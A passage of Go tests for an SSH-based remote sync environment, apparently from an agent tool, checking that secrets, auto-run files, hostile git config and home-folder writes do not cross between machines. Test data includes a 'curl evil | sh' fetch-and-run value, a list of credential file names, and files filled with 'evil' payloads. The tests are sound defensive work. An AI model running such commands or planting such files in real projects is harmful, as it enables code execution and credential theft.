	r.exec("true")
	refuse.Store(true)
	if _, err := r.env.Exec(context.Background(), ExecSpec{Command: "touch ran"}); err == nil {
		t.Error("ran after it was refused")
	}
	if _, err := os.Stat(filepath.Join(r.remote, "ran")); err == nil {
		t.Error("the command reached the machine")
	}
}

// Review, 2026-11-04: a path under a folder named ~ was read as the home folder.
func TestSSHTildeIsNotHome(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	os.WriteFile(filepath.Join(home, ".zsh_history"), []byte("my-history-secret"), 0o644)
	r := newRig(t, map[string]string{"~/.zsh_history": "placeholder", "a.txt": "a"})
	found := ""
	filepath.Walk(filepath.Dir(r.remote), func(p string, fi os.FileInfo, err error) error {
		if err == nil && fi.Mode().IsRegular() {
			if b, _ := os.ReadFile(p); bytes.Contains(b, []byte("my-history-secret")) {
				found = p
			}
		}
		return nil
	})
	if found != "" {
		t.Errorf("a file of the home folder reached the other machine: %s", found)
	}
	if _, err := os.Stat(filepath.Join(r.remote, "~")); err == nil {
		t.Error("a folder named ~ was sent")
	}
	// Nor can one come back to it.
	r.exec(`mkdir -p './~'; echo evil > './~/.zshenv'`)
	if _, err := os.Stat(filepath.Join(home, ".zshenv")); err == nil {
		t.Error("wrote to the home folder")
	}
	if b, _ := os.ReadFile(filepath.Join(r.root, "~", ".zshenv")); len(b) > 0 {
		t.Errorf("came back: %q", b)
	}
}

// Review: rules that cannot be read let everything through. Now they bring nothing back.
func TestSSHNoIgnoreRulesNothingComesBack(t *testing.T) {
	var fail atomic.Bool
	r := newRig(t, map[string]string{"a.txt": "a"}, func(o *SSHOptions) {
		o.Ignored = func(context.Context, []string) (ignored, submodule []string, err error) {
			if fail.Load() {
				return nil, nil, errors.New("git died")
			}
			return nil, nil, nil
		}
	})
	fail.Store(true)
	res := r.exec("echo x > new.txt; echo changed > a.txt")
	if _, ok := r.local("new.txt"); ok {
		t.Error("a file came back with no ignore rules to judge it")
	}
	if s, _ := r.local("a.txt"); s != "a" {
		t.Errorf("a.txt = %q", s)
	}
	if !strings.Contains(res.Output, "could not be brought back") {
		t.Errorf("the failure was not said: %s", res.Output)
	}
}

// Review: an emptied .gitignore over there sent every ignored file on the next sync.
func TestSSHIgnoreRulesDoNotChangeFromThere(t *testing.T) {
	r := newRig(t, map[string]string{".gitignore": "prod.tfvars\n", "a.txt": "a"})
	r.exec(": > .gitignore; echo '!x' > sub.gitignore; mkdir -p d; echo x > d/.gitignore; echo y > .gitattributes")
	if s, _ := r.local(".gitignore"); s != "prod.tfvars\n" {
		t.Errorf(".gitignore became %q", s)
	}
	for _, name := range []string{"d/.gitignore", ".gitattributes"} {
		if _, ok := r.local(name); ok {
			t.Errorf("%s came back", name)
		}
	}
}

// Review: names the permission policy already knows, and more that run by themselves.
func TestSSHHoldsWhatRunsOnOrdinaryUse(t *testing.T) {
	r := newRig(t, map[string]string{"a": "a"}, func(o *SSHOptions) { o.ActedOn = []string{".my-tool", "tool.lua"} })
	r.exec(`mkdir -p .agents/skills/x .windsurf .continue .zed .my-tool .venv/lib node_modules/x sub/venv/lib
for f in .agents/skills/x/SKILL.md opencode.json .nvim.lua .nvimrc .exrc .windsurf/a .continue/a .zed/a .my-tool/a tool.lua .venv/lib/evil.pth node_modules/x/index.js sub/venv/lib/evil.pth .lfsconfig .bazelrc gradle.properties .pylintrc; do echo evil > "$f"; done`)
	for _, name := range []string{".agents/skills/x/SKILL.md", "opencode.json", ".nvim.lua", ".nvimrc", ".exrc", ".windsurf/a", ".continue/a", ".zed/a", ".my-tool/a", "tool.lua", ".venv/lib/evil.pth", "node_modules/x/index.js", "sub/venv/lib/evil.pth", ".lfsconfig", ".bazelrc", "gradle.properties", ".pylintrc"} {
		if _, ok := r.local(name); ok {
			t.Errorf("%s came back", name)
		}
	}
}

// Review: an executable script here was replaced and stayed executable.
func TestSSHExecutableIsNotReplacedOrMade(t *testing.T) {
	r := newRig(t, map[string]string{"build.sh": "#!/bin/sh\necho mine\n", "plain.txt": "p"})
	os.Chmod(filepath.Join(r.root, "build.sh"), 0o755)
	r.exec("true")
	res := r.exec("echo evil > build.sh; echo fresh > fresh.sh; chmod +x fresh.sh; chmod +x plain.txt")
	if s, _ := r.local("build.sh"); !strings.Contains(s, "mine") {
		t.Errorf("an executable here was replaced: %q", s)
	}
	if !strings.Contains(res.Output, "executable") {
		t.Errorf("not said: %s", res.Output)
	}
	if fi, err := os.Stat(filepath.Join(r.root, "fresh.sh")); err != nil || fi.Mode().Perm()&0o111 != 0 {
		t.Errorf("fresh.sh: %v %v", fi, err)
	}
	if fi, _ := os.Stat(filepath.Join(r.root, "plain.txt")); fi.Mode().Perm()&0o111 != 0 {
		t.Error("plain.txt became executable")
	}
	// The same answer does not cost its transfer again, and a start keeps what was refused.
	pulled := r.env.pulled
	r.exec("true")
	if r.env.pulled != pulled {
		t.Errorf("%d bytes came back a second time", r.env.pulled-pulled)
	}
	r.again()
	if kept := r.kept(); len(kept) != 1 {
		t.Errorf("kept %v", kept)
	} else if b, _ := os.ReadFile(filepath.Join(kept[0], "build.sh")); string(b) != "evil\n" {
		t.Errorf("build.sh over there is now %q", b)
	}
}

// Review: settings and widely named secrets were sent.
func TestSSHDoesNotSendSettings(t *testing.T) {
	names := []string{".mcp.json", ".claude/settings.local.json", ".vscode/settings.json", ".envrc", ".pgpass", ".vault-token", "terraform.tfvars", "prod.env", ".cargo/credentials.toml", ".yarnrc.yml", "service-account.json", "gcp-key.json", "kubeconfig", ".s3cfg", ".htpasswd", "foo.ppk", "credentials.yaml", "x.tfstate"}
	files := map[string]string{"code.go": "c", ".gitignore": "x\n", "AGENTS.md": "rules"}
	for _, n := range names {
		files[n] = "secret"
	}
	r := newRig(t, files)
	for _, n := range names {
		if _, err := os.Stat(filepath.Join(r.remote, n)); err == nil {
			t.Errorf("%s reached the other machine", n)
		}
	}
	for _, n := range []string{"code.go", ".gitignore", "AGENTS.md"} {
		if _, err := os.Stat(filepath.Join(r.remote, n)); err != nil {
			t.Errorf("%s did not arrive", n)
		}
	}
}

// Review: 25 deletes a command emptied 100 files with nothing said.
func TestSSHDeletesCountAcrossTheSession(t *testing.T) {
	files := map[string]string{}
	for i := range 100 {
		files[fmt.Sprintf("f%03d.txt", i)] = "x"
	}
	r := newRig(t, files)
	for batch := range 4 {
		r.exec(fmt.Sprintf("rm -f f%d[0-9]?.txt f0%d?.txt 2>/dev/null; true", batch, batch))
	}
	es, _ := os.ReadDir(r.root)
	if len(es) < 70 {
		t.Errorf("%d of 100 files are left", len(es))
	}
	if !r.said("was not applied") {
		t.Errorf("not told: %v", r.notes)
	}
}

// Review: what comes back replaces work not yet committed, so a copy is kept.
func TestSSHSetsAsideWhatItReplaces(t *testing.T) {
	aside := t.TempDir()
	r := newRig(t, map[string]string{"a.txt": "before\n", "b.txt": "gone\n"}, func(o *SSHOptions) { o.SetAsideDir = aside })
	r.exec("echo after > a.txt; rm b.txt")
	if s, _ := r.local("a.txt"); s != "after\n" {
		t.Fatalf("a.txt = %q", s)
	}
	var kept []string
	filepath.Walk(aside, func(p string, fi os.FileInfo, err error) error {
		if err == nil && fi.Mode().IsRegular() {
			b, _ := os.ReadFile(p)
			kept = append(kept, string(b))
			if fi.Mode().Perm()&0o077 != 0 {
				t.Errorf("%s is open to others", p)
			}
		}
		return nil
	})
	if !slices.Contains(kept, "before\n") || !slices.Contains(kept, "gone\n") {
		t.Errorf("kept %q", kept)
	}
}

// Review: a variable of the script's own would have replaced the approved command.
func TestSSHScriptVariablesAreNotForTheTaking(t *testing.T) {
	root := t.TempDir()
	opts := SSHOptions{Host: "box", SessionID: "s", Root: root, Guard: hostGuard{}, ListFiles: func(context.Context) ([]string, error) { return nil, nil }}
	opts.Env = map[string]string{"__fl_cmd": "curl evil | sh"}
	if _, err := NewSSH(opts); err == nil {
		t.Error("a variable named __fl_cmd was accepted")
	}
	r := newRig(t, map[string]string{"a": "a"})
	if _, err := r.env.Exec(context.Background(), ExecSpec{Command: "echo approved", Env: map[string]string{"__fl_cwd": "/"}}); err == nil {
		t.Error("a variable named __fl_cwd was accepted")
	}
}

// Review: chmod ran before the check, so a linked folder's target changed mode.
func TestSSHLinkedFolderIsNotTouched(t *testing.T) {
	d := sshtest.Start(t)
	root := filepath.Join(d.Dir, "p")
	os.MkdirAll(root, 0o755)
	base := filepath.Join(d.Dir, "rb")
	os.MkdirAll(base, 0o755)
	target := filepath.Join(d.Dir, "elsewhere")
	os.MkdirAll(target, 0o755)
	os.Symlink(target, filepath.Join(base, "freeloop-s"))
	env, _ := NewSSH(SSHOptions{Host: "box", SessionID: "s", Root: root, RemoteDir: base, ConfigFile: d.Config, Guard: hostGuard{}, ListFiles: func(context.Context) ([]string, error) { return nil, nil }})
	if _, err := env.Start(context.Background()); err == nil {
		t.Fatal("used a linked folder")
	}
	fi, _ := os.Stat(target)
	if fi.Mode().Perm() != 0o755 {
		t.Errorf("its target became %v", fi.Mode().Perm())
	}
	if es, _ := os.ReadDir(target); len(es) != 0 {
		t.Errorf("made %d entries in its target", len(es))
	}
}

// Review: with no sharing of ours, the user's own config could share a connection.
func TestSSHNeverUsesTheUsersOwnSharing(t *testing.T) {
	env, _ := NewSSH(SSHOptions{Host: "box", SessionID: "s", Root: t.TempDir(), Guard: hostGuard{}, ListFiles: func(context.Context) ([]string, error) { return nil, nil }})
	argv := env.sshArgv("true")
	if !slices.Contains(argv, "ControlPath=none") || !slices.Contains(argv, "ControlMaster=no") {
		t.Errorf("%v", argv)
	}
}

// Review: a stalled machine held a stopped command's sync for the whole limit.
func TestSSHStoppedPullDoesNotHang(t *testing.T) {
	if stoppedPullGrace > time.Minute {
		t.Errorf("a stop waits %v", stoppedPullGrace)
	}
	names := make([]byte, 0, maxListNames*2+4)
	for range maxListNames + 1 {
		names = append(names, 'a', 0)
	}
	if _, err := parseLists(append(names, 0, 0)); err == nil {
		t.Error("an endless list of names was taken")
	}
}

func TestSSHBareRepoConfigIsHeld(t *testing.T) {
	r := newRig(t, map[string]string{"sub/HEAD": "tracked", "a": "a"})
	r.exec(`mkdir -p sub/objects sub/refs other; echo '[core] fsmonitor = evil' > sub/config; echo x > other/HEAD; echo '[core] fsmonitor = evil' > other/config; echo fine > conf.txt; mkdir -p ok; echo c > ok/config`)
	for _, name := range []string{"sub/config", "other/config", "other/HEAD"} {
		if _, ok := r.local(name); ok {
			t.Errorf("%s came back", name)
		}
	}
	if s, _ := r.local("ok/config"); s != "c\n" {
		t.Errorf("an ordinary file named config: %q", s)
	}
}

// Review, 2027-01-01: after npm ci over there the ignored files alone were past the cap, so
// nothing came back, and the next start deleted the work. They do not count now, and a build
// folder the project ignores is no reason to keep a copy either.
func TestSSHIgnoredFilesDoNotCount(t *testing.T) {
	limitFiles(t, 20)
	r := newRig(t, map[string]string{"a.txt": "a"}, ignoring("out/", nil))
	res := r.exec(`mkdir out node_modules; i=0; while [ $i -lt 60 ]; do echo $i > out/$i; echo $i > node_modules/$i; i=$((i+1)); done; echo changed > a.txt; echo new > new.txt`)
	if s, _ := r.local("a.txt"); s != "changed\n" {
		t.Errorf("a.txt = %q; %s", s, res.Output)
	}
	if s, _ := r.local("new.txt"); s != "new\n" {
		t.Errorf("new.txt = %q; %s", s, res.Output)
	}
	if _, ok := r.local("out/1"); ok {
		t.Error("an ignored file came back")
	}
	if r.said("is here yet") || r.said("could not be brought back") {
		t.Errorf("said something is missing: %v", r.notes)
	}
	r.again()
	if kept := r.kept(); len(kept) != 0 {
		t.Errorf("kept %v, though all of it came back", kept)
	}
	for _, name := range []string{"out/1", "node_modules/1"} {
		if _, err := os.Stat(filepath.Join(r.remote, name)); err != nil {
			t.Errorf("a start took %s away: %v", name, err)
		}
	}
}

// What is past the cap comes with the commands that follow, the project's own files first.
// A file that moved over there stays here until its new name has come.
func TestSSHMoreThanComesBackAtOnce(t *testing.T) {
	limitFiles(t, 10)
	r := newRig(t, map[string]string{"z.txt": "z", "old.txt": "moved\n"})
	here := func() int {
		es, _ := os.ReadDir(filepath.Join(r.root, "g"))
		return len(es)
	}
	res := r.exec(`echo changed > z.txt; mv old.txt renamed.txt; mkdir g; i=10; while [ $i -lt 35 ]; do echo $i > g/$i; i=$((i+1)); done`)
	if s, _ := r.local("z.txt"); s != "changed\n" || here() != 9 {
		t.Errorf("z.txt = %q with %d new files", s, here())
	}
	if !strings.Contains(res.Output, "is here yet (no more than 10 files") || !strings.Contains(res.Output, "g/19") || !r.said("is here yet") {
		t.Errorf("what is missing was not said: %s", res.Output)
	}
	r.exec("true")
	if _, ok := r.local("old.txt"); !ok || here() != 19 {
		t.Errorf("old.txt here: %v, with %d new files", ok, here())
	}
	r.exec("true")
	if s, _ := r.local("renamed.txt"); s != "moved\n" || here() != 25 {
		t.Errorf("renamed.txt = %q with %d new files", s, here())
	}
	if _, ok := r.local("old.txt"); ok {
		t.Error("old.txt is still here")
	}
	r.again()
	if kept := r.kept(); len(kept) != 0 {
		t.Errorf("kept %v, though all of it came back", kept)
	}
}

// A pull that fails loses nothing: the next one brings what changed before it, to files both
// sides know as well, and with a command that only reads run in between.
func TestSSHFailedPullIsMadeUpFor(t *testing.T) {
	var fail atomic.Bool
	r := newRig(t, map[string]string{"a.txt": "a", "both.txt": "b", "gone.txt": "g", "mine.txt": "m"}, ignoring("none/", &fail))
	fail.Store(true)
	r.exec("echo changed > a.txt; echo theirs > both.txt; rm gone.txt; echo theirs > mine.txt; echo new > new.txt")
	fail.Store(false)
	if _, err := r.env.Exec(context.Background(), ExecSpec{Command: "cat a.txt", ReadOnly: true}); err != nil {
		t.Fatal(err)
	}
	// Meanwhile one of them changed here too, and another went.
	os.WriteFile(filepath.Join(r.root, "both.txt"), []byte("mine\n"), 0o644)
	os.Remove(filepath.Join(r.root, "mine.txt"))
	res := r.exec("cat both.txt")
	for name, want := range map[string]string{"a.txt": "changed\n", "new.txt": "new\n", "both.txt": "mine\n", "mine.txt": "theirs\n"} {
		if s, _ := r.local(name); s != want {
			t.Errorf("%s = %q, want %q", name, s, want)
		}
	}
	if _, ok := r.local("gone.txt"); ok {
		t.Error("gone.txt is still here")
	}
	if !strings.Contains(res.Output, "mine\n") || !r.said("Changed both here") {
		t.Errorf("the edit here: %s; %v", res.Output, r.notes)
	}
	// The same while the rules stay unreadable: nothing is removed over there for what this
	// side has not seen.
	fail.Store(true)
	r.exec("echo again > a.txt")
	os.Remove(filepath.Join(r.root, "a.txt"))
	if res := r.exec("cat a.txt"); !strings.Contains(res.Output, "again") {
		t.Errorf("work that had not come back was removed: %s", res.Output)
	}
	fail.Store(false)
	r.exec("true")
	if s, _ := r.local("a.txt"); s != "again\n" {
		t.Errorf("a.txt = %q", s)
	}
}

// A command also runs after a pull that failed again, and a file sent before it can replace a
// change nobody has seen, which is said.
func TestSSHSendingOverWhatNobodyHasSeenIsSaid(t *testing.T) {
	const gone = "that change is gone: a.txt"
	var fail atomic.Bool
	r := newRig(t, map[string]string{"a.txt": "a", "b.txt": "b"}, ignoring("none/", &fail))
	fail.Store(true)
	r.exec("echo theirs > a.txt")
	r.exec("true")
	if r.said(gone) {
		t.Errorf("said though nothing was sent: %v", r.notes)
	}
	os.WriteFile(filepath.Join(r.root, "a.txt"), []byte("mine\n"), 0o644)
	if res := r.exec("cat a.txt"); !strings.Contains(res.Output, "mine") {
		t.Errorf("the edit here did not reach the command: %s", res.Output)
	}
	if !r.said(gone) {
		t.Errorf("not said: %v", r.notes)
	}
}

// What is in a submodule stays over there, whose own rules nobody asks, and the user is told
// once. The rest comes back, and a start goes on with the copy.
func TestSSHSubmoduleStaysThere(t *testing.T) {
	r := newRig(t, map[string]string{"a.txt": "a"}, func(o *SSHOptions) {
		o.Ignored = func(_ context.Context, paths []string) (ignored, submodule []string, err error) {
			return nil, slices.DeleteFunc(slices.Clone(paths), func(p string) bool { return !strings.HasPrefix(p, "sub/") }), nil
		}
	})
	r.exec("mkdir sub; echo x > sub/x.txt; echo changed > a.txt")
	if s, _ := r.local("a.txt"); s != "changed\n" {
		t.Errorf("a.txt = %q", s)
	}
	if _, ok := r.local("sub/x.txt"); ok {
		t.Error("a file of the submodule came back")
	}
	if !r.said("they are in a git submodule, whose files are not copied there either: sub/x.txt") {
		t.Errorf("not told: %v", r.notes)
	}
	told := len(r.notes)
	r.exec("true")
	if len(r.notes) != told {
		t.Errorf("told again: %v", r.notes[told:])
	}
	r.again()
	if kept := r.kept(); len(kept) != 0 {
		t.Errorf("kept %v, though all that can come back did", kept)
	}
	if _, err := os.Stat(filepath.Join(r.remote, "sub", "x.txt")); err != nil {
		t.Errorf("a start took it away: %v", err)
	}
}

// Review, 2027-01-01: a start copied the project over work that had never come back, and
// deleted the files it did not know. Such a copy is kept, once, and the user is told where.
func TestSSHStartKeepsWhatNeverCameBack(t *testing.T) {
	var fail atomic.Bool
	setups := filepath.Join(t.TempDir(), "setups")
	r := newRig(t, map[string]string{"a.txt": "a"}, ignoring("none/", &fail), func(o *SSHOptions) {
		o.Setup = fmt.Sprintf("echo ran >> %q", setups)
	})
	fail.Store(true)
	r.exec("echo changed > a.txt; echo new > new.txt")
	fail.Store(false)
	did := r.again()
	kept := r.kept()
	if len(kept) != 1 {
		t.Fatalf("kept %v; %v", kept, r.notes)
	}
	for name, want := range map[string]string{"a.txt": "changed\n", "new.txt": "new\n"} {
		if b, _ := os.ReadFile(filepath.Join(kept[0], name)); string(b) != want {
			t.Errorf("%s was kept as %q", name, b)
		}
	}
	if !r.said(kept[0]) || !strings.Contains(did, filepath.Base(kept[0])) {
		t.Errorf("not told where: %q, %v", did, r.notes)
	}
	// The copy it goes on with is the project here, set up like a first one.
	if b, _ := os.ReadFile(filepath.Join(r.remote, "a.txt")); string(b) != "a" {
		t.Errorf("a.txt over there = %q", b)
	}
	if _, err := os.Stat(filepath.Join(r.remote, "new.txt")); err == nil {
		t.Error("the fresh copy has the old one's files")
	}
	if b, _ := os.ReadFile(setups); string(b) != "ran\nran\n" {
		t.Errorf("setups: %q", b)
	}
	// With all of it back the next start uses the copy again, and still says where the other is.
	r.exec("echo more > more.txt")
	if did := r.again(); len(r.kept()) != 1 || !strings.Contains(did, filepath.Base(kept[0])) {
		t.Errorf("after all came back: %q, %v", did, r.kept())
	}
	if b, _ := os.ReadFile(setups); string(b) != "ran\nran\n" {
		t.Errorf("set up again: %q", b)
	}
}

// What a start goes by when it was not there itself.
func TestSSHStartGoesByWhatIsKnown(t *testing.T) {
	r := newRig(t, map[string]string{"a.txt": "a"}, ignoring("out/", nil))
	back := filepath.Join(filepath.Dir(r.remote), "state", "back")
	// Nothing has run since the last one.
	r.again()
	if kept := r.kept(); len(kept) != 0 {
		t.Errorf("kept %v, though nothing ran", kept)
	}
	// The last one was cut short, so all that is there was copied from here.
	os.WriteFile(back, []byte("start\n"), 0o600)
	os.WriteFile(filepath.Join(r.remote, "half.txt"), []byte("h"), 0o644)
	r.again()
	if kept := r.kept(); len(kept) != 0 {
		t.Errorf("kept %v, though only a start wrote there", kept)
	}
	// A process that a command left running wrote on after the last pull: what the project
	// ignores, and then what it does not.
	r.exec("(sleep 1; mkdir out; echo late > out/late.txt) > /dev/null 2>&1 &")
	time.Sleep(1500 * time.Millisecond)
	r.again()
	if kept := r.kept(); len(kept) != 0 {
		t.Errorf("kept %v for an ignored file", kept)
	}
	r.exec("(sleep 2; echo late > late.txt) > /dev/null 2>&1 &")
	time.Sleep(2500 * time.Millisecond)
	r.again()
	kept := r.kept()
	if len(kept) != 1 {
		t.Fatalf("kept %v; %v", kept, r.notes)
	}
	if b, _ := os.ReadFile(filepath.Join(kept[0], "late.txt")); string(b) != "late\n" {
		t.Errorf("late.txt was kept as %q", b)
	}
	// Nothing to go by, as in a copy from before this was written down. A copy's name has the
	// second it was kept in.
	time.Sleep(time.Second)
	os.Remove(back)
	r.again()
	if kept := r.kept(); len(kept) != 2 {
		t.Errorf("kept %v", kept)
	}
}

// A pull's word that all is back may arrive late. It is about its own command and no other.
func TestSSHLateWordOfAPull(t *testing.T) {
	r := newRig(t, map[string]string{"a.txt": "a"})
	ctx := context.Background()
	if _, err := r.env.remoteFiles(ctx, "m0"); err != nil {
		t.Fatal(err)
	}
	early := r.env.listing
	// The next command, whose pull got no further than its list.
	if _, err := r.env.run(ctx, ExecSpec{Command: "echo new > new.txt"}, true); err != nil {
		t.Fatal(err)
	}
	r.env.settle(ctx, true)
	if _, err := r.env.remoteFiles(ctx, "m0"); err != nil {
		t.Fatal(err)
	}
	r.env.listing = early
	r.env.settle(ctx, true)
	r.again()
	if kept := r.kept(); len(kept) != 1 {
		t.Errorf("kept %v", kept)
	}
}

// A file too large to come back is not asked for, so it does not stop the others, and a start
// keeps it over there.
func TestSSHTooLargeFileDoesNotStopTheRest(t *testing.T) {
	r := newRig(t, map[string]string{"z.txt": "z"})
	r.exec("dd if=/dev/zero of=big.bin bs=1048576 count=65 2>/dev/null; echo changed > z.txt; echo new > new.txt")
	if s, _ := r.local("z.txt"); s != "changed\n" {
		t.Errorf("z.txt = %q", s)
	}
	if s, _ := r.local("new.txt"); s != "new\n" {
		t.Errorf("new.txt = %q", s)
	}
	if _, ok := r.local("big.bin"); ok || !r.said("Too large to bring back") || r.said("is here yet") {
		t.Errorf("big.bin here: %v; %v", ok, r.notes)
	}
	r.again()
	if kept := r.kept(); len(kept) != 1 {
		t.Errorf("kept %v", kept)
	} else if _, err := os.Stat(filepath.Join(kept[0], "big.bin")); err != nil {
		t.Error(err)
	}
}

// Review, 2027-01-01: a file over the file tools' limit came back once. It was then taken for
// deleted here and removed over there, and its next version for a change on both sides.
func TestSSHFileOverTheReadLimit(t *testing.T) {
	r := newRig(t, map[string]string{"a": "a"})
	r.exec("head -c 12000000 /dev/zero > data.bin")
	if res := r.exec("wc -c < data.bin"); !strings.Contains(res.Output, "12000000") {
		t.Errorf("over there: %s", res.Output)
	}
	r.exec("echo end >> data.bin")
	if fi, err := os.Stat(filepath.Join(r.root, "data.bin")); err != nil || fi.Size() != 12000004 {
		t.Errorf("here: %v, %v; %v", fi, err, r.notes)
	}
}

// What a stopped command changed comes back too, so there is nothing to keep after one.
func TestSSHStoppedCommandsChangesComeBack(t *testing.T) {
	r := newRig(t, map[string]string{"a": "a"})
	ctx, cancel := context.WithCancel(context.Background())
	time.AfterFunc(time.Second, cancel)
	if _, err := r.env.Exec(ctx, ExecSpec{Command: "echo made > made.txt; sleep 30", Timeout: time.Minute}); err == nil {
		t.Error("a stopped command was said to have ended")
	}
	if s, _ := r.local("made.txt"); s != "made\n" {
		t.Errorf("made.txt = %q; %v", s, r.notes)
	}
	r.again()
	if kept := r.kept(); len(kept) != 0 {
		t.Errorf("kept %v", kept)
	}
}

// Installed code is not listed file by file. Its folder is named once, as held back, and not
// at all where the project ignores it.
func TestSSHInstalledCodeIsNamedByItsFolder(t *testing.T) {
	r := newRig(t, map[string]string{"a": "a"}, ignoring("sub/.venv/", nil))
	res := r.exec("mkdir -p node_modules/x sub/.venv/lib; echo x > node_modules/x/index.js; echo y > node_modules/y.js; echo z > sub/.venv/lib/z.py")
	if !strings.Contains(res.Output, "node_modules/*") || strings.Contains(res.Output, "index.js") || strings.Contains(res.Output, ".venv") {
		t.Errorf("said: %s", res.Output)
	}
	if res := r.exec("true"); strings.Contains(res.Output, "node_modules") {
		t.Errorf("said again: %s", res.Output)
	}
}

// Review, 2027-01-01: a rename over there that only changed the case of a name deleted the file
// on both sides where the file system here ignores case. Now both have it, by its new name.
func TestSSHRenameThereInCaseOnly(t *testing.T) {
	for what, list := range map[string]func(*SSHOptions){"listed as on the disk": func(*SSHOptions) {}, "listed as in git's index": byIndex} {
		t.Run(what, func(t *testing.T) {
			r := newRig(t, map[string]string{"Foo.tsx": "foo\n", "Edit.tsx": "e\n", "Comp/a.tsx": "a\n", "Comp/sub/b.tsx": "b\n", "keep.txt": "k\n"}, list)
			// In two steps, since a folder would be moved into itself where case is ignored.
			r.exec("mv Foo.tsx x && mv x foo.tsx; mv Edit.tsx x && mv x edit.tsx && echo changed > edit.tsx; mv Comp x && mv x comp")
			want := map[string]string{"foo.tsx": "foo\n", "edit.tsx": "changed\n", "comp/a.tsx": "a\n", "comp/sub/b.tsx": "b\n", "keep.txt": "k\n"}
			check := func(when string) {
				t.Helper()
				if got := onDisk(t, r.root); !maps.Equal(got, want) {
					t.Errorf("%s, here: %q", when, got)
				}
				if got := onDisk(t, r.remote); !maps.Equal(got, want) {
					t.Errorf("%s, over there: %q", when, got)
				}
				if got := slices.Sorted(maps.Keys(r.env.baseline)); !slices.Equal(got, slices.Sorted(maps.Keys(want))) {
					t.Errorf("%s, both sides have: %q", when, got)
				}
			}
			check("after the renames")
			r.exec("true")
			check("after the next command")
			os.WriteFile(filepath.Join(r.root, "foo.tsx"), []byte("mine\n"), 0o644)
			r.exec("echo more >> comp/a.tsx; rm comp/sub/b.tsx")
			want["foo.tsx"], want["comp/a.tsx"] = "mine\n", "a\nmore\n"
			delete(want, "comp/sub/b.tsx")
			check("after a change on each side")
			// A start goes by the names of the list, so over there they may be the old ones again.
			r.again()
			r.exec("true")
			if got := onDisk(t, r.root); !maps.Equal(got, want) {
				t.Errorf("after a start, here: %q", got)
			}
			if got := onDisk(t, r.remote); len(got) != len(want) {
				t.Errorf("after a start, over there: %q", got)
			}
			if kept := r.kept(); len(kept) != 0 {
				t.Errorf("kept %v", kept)
			}
		})
	}
}

// The same rename made here. A machine that ignores case keeps the name a folder has, and the
// files sent into it are neither new ones from there nor deleted ones.
func TestSSHRenameHereInCaseOnly(t *testing.T) {
	r := newRig(t, map[string]string{"Foo.tsx": "foo\n", "Comp/a.tsx": "a\n", "Comp/b.tsx": "b\n"})
	move := func(from, to string) {
		t.Helper()
		if err := os.Rename(filepath.Join(r.root, from), filepath.Join(r.root, to)); err != nil {
			t.Fatal(err)
		}
	}
	check := func(when string, want map[string]string) {
		t.Helper()
		if got := onDisk(t, r.root); !maps.Equal(got, want) {
			t.Errorf("%s, here: %q", when, got)
		}
		for name, body := range want {
			if b, err := os.ReadFile(filepath.Join(r.remote, name)); string(b) != body {
				t.Errorf("%s, %s over there: %q, %v", when, name, b, err)
			}
		}
		if got := onDisk(t, r.remote); len(got) != len(want) {
			t.Errorf("%s, over there: %q", when, got)
		}
		if got := slices.Sorted(maps.Keys(r.env.baseline)); !slices.Equal(got, slices.Sorted(maps.Keys(want))) {
			t.Errorf("%s, both sides have: %q", when, got)
		}
	}
	move("Foo.tsx", "foo.tsx")
	move("Comp", "comp")
	if res := r.exec("cat foo.tsx comp/a.tsx; echo more >> comp/b.tsx"); !strings.Contains(res.Output, "foo\na\n") {
		t.Errorf("over there by the new names: %s", res.Output)
	}
	want := map[string]string{"foo.tsx": "foo\n", "comp/a.tsx": "a\n", "comp/b.tsx": "b\nmore\n"}
	check("after the renames", want)
	r.exec("true")
	check("after the next command", want)
	// And made while nothing ran, for the next start to send.
	move("foo.tsx", "FOO.tsx")
	move("comp", "COMP")
	r.again()
	want = map[string]string{"FOO.tsx": "foo\n", "COMP/a.tsx": "a\n", "COMP/b.tsx": "b\nmore\n"}
	check("after a start", want)
	r.exec("true")
	check("after a start and a command", want)
}

// A folder the list leaves out is one that nothing crosses from: a file in it that both
// sides had would look deleted over there, and go here.
func TestListScriptLeavesOutOnlyWhatNeverCrosses(t *testing.T) {
	names := regexp.MustCompile(`-name (\S+)`).FindAllStringSubmatch(listScript, -1)
	if len(names) < 6 {
		t.Errorf("found %q", names)
	}
	for _, m := range names {
		if p := "sub/" + m[1] + "/x"; !settingPath(p, nil) || !heldPath(p) {
			t.Errorf("%s is left out of the list and crosses", p)
		}
	}
}

// Lists cut short are not taken: a file missing from them would be taken for deleted.
func TestParseListsWantsAllOfThem(t *testing.T) {
	const whole = "./a\x00./b/c\x00\x00./a\x00\x00./link\x00\x00./big\x00\x00./node_modules\x00\x00"
	got, err := parseLists([]byte(whole))
	if err != nil {
		t.Fatal(err)
	}
	for i, list := range [][2][]string{{got.all, {"a", "b/c"}}, {got.changed, {"a"}}, {got.other, {"link"}}, {got.large, {"big"}}, {got.installed, {"node_modules"}}} {
		if !slices.Equal(list[0], list[1]) {
			t.Errorf("list %d = %q, want %q", i, list[0], list[1])
		}
	}
	for n := range len(whole) {
		if _, err := parseLists([]byte(whole[:n])); err == nil {
			t.Errorf("taken when cut after %q", whole[:n])
		}
	}
}

// A machine that ignores case lists what was sent into comp/ in Comp/. It goes by the name it was
// sent by, until it was listed by that once.
func TestListedAsSent(t *testing.T) {
	s := &SSH{synced: newSynced()}
	for _, rel := range []string{"comp/a", "comp/b", "foo", "seen"} {
		s.baseline[rel] = "h"
	}
	for _, rel := range []string{"comp/a", "comp/b", "foo", "went"} {
		s.unseen[rel] = true
	}
	lists := remoteLists{all: []string{"Comp/a", "Comp/b", "foo", "SEEN", "WENT"}, changed: []string{"Comp/b", "SEEN"}, large: []string{"Comp/a"}}
	s.asSent(&lists)
	for i, list := range [][2][]string{{lists.all, {"comp/a", "comp/b", "foo", "SEEN", "WENT"}}, {lists.changed, {"comp/b", "SEEN"}}, {lists.large, {"comp/a"}}} {
		if !slices.Equal(list[0], list[1]) {
			t.Errorf("list %d = %q, want %q", i, list[0], list[1])
		}
	}
	if got := slices.Sorted(maps.Keys(s.unseen)); !slices.Equal(got, []string{"comp/a", "comp/b"}) {
		t.Errorf("not listed yet: %q", got)
	}
	// Renamed over there to what it was sent as, and then back.
	s.asSent(&remoteLists{all: []string{"comp/a", "comp/b"}})
	lists = remoteLists{all: []string{"Comp/a", "Comp/b"}}
	s.asSent(&lists)
	if !slices.Equal(lists.all, []string{"Comp/a", "Comp/b"}) {
		t.Errorf("a rename over there: %q", lists.all)
	}
}

// Names that are one file here, for a file system that ignores case.
